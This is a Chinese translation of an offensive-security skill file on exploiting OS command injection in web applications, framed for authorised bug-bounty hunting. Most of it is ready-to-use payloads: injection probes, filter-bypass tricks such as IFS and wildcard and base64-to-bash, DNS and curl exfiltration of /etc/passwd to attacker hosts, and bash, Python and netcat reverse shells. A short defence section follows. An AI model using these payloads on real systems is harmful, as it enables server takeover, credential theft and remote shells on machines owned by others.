---
name: command-injection-os-level
title: 操作系统命令注入
description: 识别并利用操作系统命令注入漏洞 —— 即 Web 应用不安全地将用户输入传入系统 Shell 命令。当应用具有 ping 工具、文件转换、网络诊断或 PDF 生成器功能时，使用本技能执行任意系统命令并实现远程代码执行（RCE）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [command-injection, rce, os-injection, blind-injection, bug-hunting, shell]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/command-injection-os-level/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 操作系统命令注入

## 使用场景
- 当应用暴露通常依赖底层操作系统二进制程序的功能时（例如 `ping`、`nslookup`、`traceroute`、`ffmpeg`、`pdfgen`）。
- 当输入参数似乎直接与文件系统或网络服务交互时（例如 `?ip=127.0.0.1` 或 `?folder=/tmp`）。
- 将盲注或可见回显类缺陷升级为完整的、系统级远程代码执行（RCE）。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：注入检测（可见响应）

```text
# 概念：如果开发者执行 `ping -c 3 $USER_INPUT`，我们可以利用 Shell
# 元字符来串联我们自己的命令。

# 常见元字符：
;    （命令分隔符 - Linux）
|    （管道 - Linux/Windows）
||   （OR 运算符 - 若前一条失败则执行后一条）
&&   （AND 运算符 - 若前一条成功则执行后一条）
`cmd` 或 $(cmd)（命令替换）
%0a  （换行符 / URL 编码）

# 1. 基础探测
# 如果预期输入为 127.0.0.1：
?ip=127.0.0.1;id
?ip=127.0.0.1|whoami
?ip=127.0.0.1||whoami
?ip=127.0.0.1%0awhoami
?ip=$(whoami)

# 2. 分析输出
# 如果响应包含 `uid=1000(www-data) gid=1000(www-data)`，则确定存在命令注入漏洞。
```

### 阶段 2：绕过过滤器与限制

```text
# 概念：WAF 或开发者可能尝试过滤空格、斜杠或特定单词（如 `cat` 或 `flag`）。

# 1. 绕过空格过滤
# 使用输入字段分隔符（IFS）、花括号扩展或重定向。
;cat<target.txt            # 用重定向代替空格
;cat${IFS}target.txt       # 使用内部字段分隔符
;{cat,target.txt}          # 花括号扩展

# 2. 绕过黑名单命令（例如 'cat' 或 'whoami' 被阻止）
# 使用引号、斜杠注入或通配符来拆分单词。
w'h'o'a'm'i
w"h"o"a"m"i
wh$@oami
/b?n/?at /e*c/pas*wd       # 以通配符执行 /bin/cat /etc/passwd

# 3. 编码绕过
# 发送 Base64 编码的命令，并在运行时解码。
;echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | bash
```

### 阶段 3：盲命令注入（基于时间）

```text
# 概念：命令在服务器上执行，但网页不显示输出。

# 1. 时间延迟 Payload
# 强制服务器等待。如果页面耗时 10 秒加载，你就证明了命令执行。
?ip=127.0.0.1;sleep 10
?ip=127.0.0.1|ping -c 10 127.0.0.1

# 2. 为什么重要：
# 虽然你看不到输出，但你现在可以推断数据或发起 OOB 外泄。
```

### 阶段 4：盲命令注入（带外 OOB）

```text
# 概念：通过 DNS 或 HTTP 请求，将执行结果发送到你可控的服务器
# （如 Burp Collaborator 或 VPS）。

# 1. DNS 外泄（最适合出口受限的网络）
# 服务器将解析 `whoami.attacker.com`，使你可以在 DNS 日志中看到用户名。
;nslookup `whoami`.attacker-controlled-domain.com

# 2. HTTP 外泄（使用 curl/wget）
;curl http://attacker.com/log?data=$(cat /etc/passwd | base64 -w 0)

# 3. 升级为反弹 Shell
# 如果你拥有 RCE，建立回连你机器的持久连接。
;bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
;python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("sh")'
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Inject `;id` into parameter] --> B{Visible Output?}
    B -->|Yes| C[Visible Injection: Read Files & Exploit]
    B -->|No| D[Inject `;sleep 10`]
    D --> E{Does page delay?}
    E -->|Yes| F[Blind Injection: Exfiltrate via OOB DNS/HTTP]
    E -->|No| G[Try alternative separators /||/&&/%0a]
```


## 🔵 蓝队检测与防御
- **避免使用操作系统命令**：最好的防御是永远不要从应用代码中调用操作系统命令。改用编程语言原生 API（例如，不要在 Bash 中调用 `ping`，而应使用 Ruby/Python 的 socket 库）。
- **严格参数化**：如果调用操作系统进程不可避免，请使用不会调用 Shell 包装器的安全 API。
  - Python：使用 `subprocess.run(["ping", "-c", "3", user_input])`，而不是 `os.system("ping " + user_input)`，后者会启动一个存在漏洞的 Shell。
- **输入清洗**：严格白名单化输入格式（例如对 IP 地址使用正则 `^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$`）。
- **EDR 监控**：对 Web 服务器进程（Apache/nginx/tomcat）启动可疑子进程（`/bin/sh`、`cmd.exe`、`curl`、`nc`）的行为发出告警。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 命令注入 | 利用应用使用不可信用户输入拼接系统 Shell 命令的缺陷 |
| Shell 元字符 | 如 `;`、`|`、`&` 等对命令行解释器具有特殊含义的字符，允许执行多条命令 |
| 盲 RCE | 输出未返回给攻击者 HTTP 响应的代码执行，需要间接验证（时间或带外） |
| IFS | Internal Field Separator；决定字符串如何拆分的 Shell 变量。对绕过空格过滤极为有用 |

## 输出格式
```
漏洞赏金报告：诊断工具中的命令注入
=======================================================
漏洞：操作系统命令注入（远程代码执行）
严重程度：严重（CVSS 10.0）
端点：POST /admin/network/ping

描述：
“Ping Utility”功能将 `target_ip` 参数直接传入后端服务器上未经清洗的 `os.system()` 调用。通过附加 Shell 元字符，攻击者可以在底层 Linux 操作系统上执行任意命令。

复现步骤：
1. 登录管理后台并打开 Ping Utility。
2. 在 IP 字段中提交以下 Payload：`127.0.0.1; whoami`
3. 服务器响应包含 ping 命令的输出，随后是 `root`。
4. 提交反弹 Shell Payload：`127.0.0.1; nc -e /bin/sh 10.0.0.5 4444`

影响：
严重。攻击者以 `root` 身份实现未认证的远程代码执行，导致服务器完全失陷、数据库外泄，并在 AWS VPC 内横向移动。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- OWASP：[命令注入](https://owasp.org/www-community/attacks/Command_Injection)
- PortSwigger：[操作系统命令注入](https://portswigger.net/web-security/os-command-injection)
- PayloadsAllTheThings：[命令注入](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/command-injection-os-level/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
